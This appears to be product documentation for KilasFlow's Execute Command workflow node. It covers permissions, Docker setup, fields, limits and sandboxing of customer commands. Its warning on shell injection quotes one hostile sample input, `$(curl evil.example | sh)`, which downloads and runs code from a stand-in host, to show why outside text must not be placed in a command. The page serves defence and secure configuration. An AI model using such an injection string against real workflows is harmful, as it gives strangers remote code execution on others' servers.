---
title: Execute Command
description: Run a program such as FFmpeg on KilasFlow's own server from a workflow, how to put data into a command without handing out a shell, and who has the node.
---

The **Execute Command** node (`kilasflow.executeCommand`) runs a command where
KilasFlow itself runs, on that machine or in that container, and goes on with
what it printed. It is how a workflow makes a video with FFmpeg, converts a
document, or starts a script you already have.

:::caution[Whoever can edit a workflow there can run commands on your server]
A command runs as KilasFlow's own user and reaches what that user reaches: its
files, its database, its network. That is the point of the node on a server of
your own. Give an account in the server's own workspace only to people you would
give a shell, and run KilasFlow as a user of its own, never as root.
:::

## Who has it

| Workspace | Execute Command |
| --- | --- |
| The server's own, where its owner works | is there from its first owner on; a server that ran [without a sign-in](#a-server-that-ran-without-a-sign-in) has to be told |
| A workspace made for a customer through the [tenant API](/operate/tenants/) | is not there, until you [grant](#give-it-to-a-customers-workspace) it |
| An [embedded editor](/guides/embedding/) or a [scoped API key](/operate/tenants/), in any workspace | cannot place it, or run a workflow that has it by itself |

Keep customers out of the server's own workspace: it is yours. An embedded editor
there can still call a sub-workflow you publish and grant to it, commands
included, with input of its own: that is what such a grant is for. So can a scoped
key that is not bound to one workflow, for each active workflow of the workspace:
from an Execute Workflow node, or on a schedule. The command stays the one you
wrote. Give such a key only to somebody who may start all of them.

A new server [asks everybody to sign in](/operate/security/#who-can-use-the-server)
from its first visit, so its owner has the node at once. A server that runs
without a sign-in takes everybody who reaches its port for its owner, so no
command runs there. The node is not in the picker then, and one that is in a
workflow already, as from an import, says why. On a machine only you can reach, set
`KILASFLOW_COMMANDS_MODE=on`.

### A server that ran without a sign-in

Creating its owner account closes the door, and what came in before stays: a
workflow with a webhook, a run that waits, an API key. If somebody else reached the
server then, those would have a shell on it the moment commands ran. So they do not
run by themselves on a server that ever ran without a sign-in, nor on one upgraded
from 0.1.0, which kept no record of it. When you have an owner account:

1. Look through the workflows, the active ones first, and the API keys. Remove what
   you do not know. If only you could reach the server, there is nothing to find.
2. Set `KILASFLOW_COMMANDS_MODE=on` and restart it.

Every process of the server needs the same `auth.enabled`: an API without a sign-in
beside a worker with one lets anybody write what the worker runs.

### The workspace, and switching it off

The server's own workspace is `default`, or the one `auth.bootstrap_tenant` names.

`KILASFLOW_COMMANDS_MODE=off` switches it off for everybody. Naming it in
[`nodes.deny`](/guides/tenant-scoped-nodes/#allowing-or-denying-built-in-nodes)
also refuses to activate a workflow that has it.

## In Docker

The published image holds KilasFlow and nothing else: no shell, no FFmpeg, no
fonts, so the node does not run there. `Dockerfile.commands` puts the server into
an image that has them, and the overlay beside it builds and runs that image:

```sh
docker compose -f compose.yaml -f compose.commands.yaml up -d --build
```

Name more Debian packages in `.env`, and build again:

```sh
KILASFLOW_COMMANDS_PACKAGES=imagemagick python3
```

The image keeps files in `/app/data/files`, on the data volume, and takes files
up to 128 MiB. KilasFlow's own defaults are 8 MiB for an answer from another
service (`outbound.max_response_bytes`) and 16 MiB for a stored file
(`binary.max_bytes`), which a video rarely fits. A command in it reaches the
container, not the machine around it.

## Use it

| Field | |
| --- | --- |
| **Run** | A shell command, or a program and its arguments. |
| **Command** | One or more lines for `/bin/sh`. |
| **Program**, **Arguments** | The program's name or path, and one argument to a row. No shell reads them, so an argument can hold any text. |
| **Variables** | Environment variables for the command, for text that comes from somewhere else. |
| **Execute Once** | On, it runs for the first item. Off, for each item, one after another. |
| **Options** | Text for the standard input, a time limit, and **Never Error**. |

It answers with one item:

```json
{ "exitCode": 0, "stdout": "…", "stderr": "…" }
```

An exit code other than 0 fails the node with the end of what the command
printed, unless **Never Error** is on. FFmpeg writes its progress to the standard
error, so text there is no failure.

### Files

A command starts in the workspace's own files folder, the one **Read/Write Files
from Disk** uses, so a relative name means the same file in both: write
`in.mp4` with that node, run `ffmpeg -y -i in.mp4 out.mp4`, and read `out.mp4`
back. The folder is `files.root` with the workspace's name below it; without
`files.root` it is below `commands.root`, and Read/Write Files from Disk is off.

Two runs at once share that folder. Put `$RUN` in the names, with a variable
`RUN` set to `{{ $execution.id }}`, or let one workflow run at a time.

### Never put somebody else's text into the command

An expression in **Command** becomes part of what the shell reads. With

```sh
echo "{{ $json.message }}" >> log.txt
```

a chat message of `$(curl evil.example | sh)` is not logged. It is run. Quotes do
not help, because the text can hold a quote too.

:::danger[Anybody who can send that text can then run programs on your server]
They need no account. It is enough that a workflow with such a command is active and
takes the text from a webhook, a form, a chat, an e-mail, a sheet others can edit, an
AI model, or the items another workflow or a scoped key hands to a sub-workflow.
:::

Such text belongs in one of these:

- **Variables.** Add `MESSAGE` with the value `{{ $json.message }}`, and write
  `"$MESSAGE"` in the command, quotes included. The shell does not read what is
  in a variable.

  ```sh
  printf '%s\n' "$MESSAGE" >> log.txt
  ```

- **Program and arguments.** Each argument arrives as it is. Put `--` before one
  that comes from outside if the program knows it: many read text that starts
  with `-` as an option.

- **Standard Input**, for a program that reads it.

What the program does with the text is a question of its own. FFmpeg's filters
have special characters, and a file name can hold `../`.

## What a command gets

The server's own settings are never in a command's environment, the encryption
key and the database's address among them. In the server's own workspace it gets
`PATH`, `HOME`, `USER`, `LOGNAME`, `LANG`, `LC_ALL`, `TZ` and `TMPDIR`, and what
you name in `commands.variables`.

That keeps a secret out of `env`, and out of a log. It is no wall against
somebody who can edit the workflow: a command runs as the server's user, and
reads what that user can read, such as a `config.yaml` or the database file.

## Limits

| Setting | Default | |
| --- | --- | --- |
| `commands.timeout` | 30 minutes | Ends a command and everything it started. |
| `commands.max_output_bytes` | 1 MiB | More on the standard output ends it. Of the standard error the end is kept. |
| `commands.max_memory_mb` | 2048 | For the command and all it started together. |
| `commands.max_processes` | 256 | The same. A customer's command may have four threads for each, or fewer where the container or service has a limit of its own: about a third of that limit is shared by `commands.max_concurrent` of them. |
| `commands.max_concurrent` | 4 | Commands at once. The next one waits, on its workflow's time. |

A run has a [time limit](/operate/limits/) of its own, two minutes unless the
workflow's settings name another, and it ends the command too. Rendering takes
longer than that easily: raise it in the workflow's settings.

One file can be 2 GiB at most. A command has no terminal and cannot ask for a
password, so `sudo` does not work. New files are readable by the server's user
alone. Everything a command starts ends with it, a program sent to the background
included: it is no way to start a service.

When the server is killed, its commands end with it, and the run starts again
once the server is back, as every [stored run](/concepts/execution-model/) does.
A command may then run a second time, so let it write over its result (`ffmpeg
-y`) rather than add to it.

## Give it to a customer's workspace

Name the node and the workspace, in the configuration:

```yaml
nodes:
  grant:
    - kilasflow.executeCommand=acme
```

or in that tenant's settings, which only the operator can write:

```sh
curl -X PATCH "$KILASFLOW_URL/api/v1/tenants/acme" \
  -H "Authorization: Bearer $OPERATOR_KEY" -H "Content-Type: application/json" \
  -d '{"settings":{"nodes":{"grant":["kilasflow.executeCommand"]}}}'
```

A customer's commands do not run as the owner's do. The kernel keeps each one to
that workspace's folder and a temporary folder of its own, beside the system's
programs, which it can read and run. It has no network at all, and it cannot see
the server's files, another workspace's, or their processes. This needs Linux
6.12 or newer and a server that does not run as root. Anywhere else a customer's
command is refused, and the owner's still run.

What is left open, and yours to weigh:

- **Disk space.** Nothing bounds what a workspace's folder holds together. Put
  `files.root` and `commands.root` on a volume of their own, or one with quotas,
  so that a full one does not stop the database.
- **The processor.** A command can use every core until its time limit. Bound the
  container or the service.
- **Memory.** The limit adds up what the command's processes hold, five times a
  second. It stops a program that takes too much, and not one that hides it, in
  filled pipes and sockets for example. Give the container or the service a limit of
  its own, as `compose.commands.yaml` does: at that one the kernel ends the command
  and not the server.
- **Processes and threads.** A command that starts very many at once is ended within
  a fraction of a second. Until then it can take the places other commands need: one
  that starts in that moment, yours included, waits up to two seconds, and then fails
  with "too many processes run beside KilasFlow", or is refused a process. Run it
  again. The server keeps places for itself. Linux counts these for each user, also
  outside the container, so run KilasFlow as a user that nothing else on the machine
  has, another KilasFlow container included. Give the container a `pids_limit`, as
  `compose.commands.yaml` does; without one, commands stay within about a third of
  what the machine's memory can hold. Every customer's command can count on about 300
  threads with 4096, and on about 65 with 1024; less is too small for customers.
  FFmpeg starts a few for every core it sees, so on a machine with many cores raise
  the limit, or give FFmpeg `-threads 4`.
- **The kernel.** A command runs on the same kernel as the server. For customers
  you do not know, a machine or container of its own is the stronger wall.

## Templates from n8n

n8n's Execute Command imports as this node. The import says what to check: the
programs a command calls and the paths it names have to be where KilasFlow runs,
and a command that holds an expression is imported as written and pointed out,
for the reason [above](#never-put-somebody-elses-text-into-the-command).

A template that renders a video usually needs three things: the image above,
`files.root`, and larger `outbound.max_response_bytes` and `binary.max_bytes`.
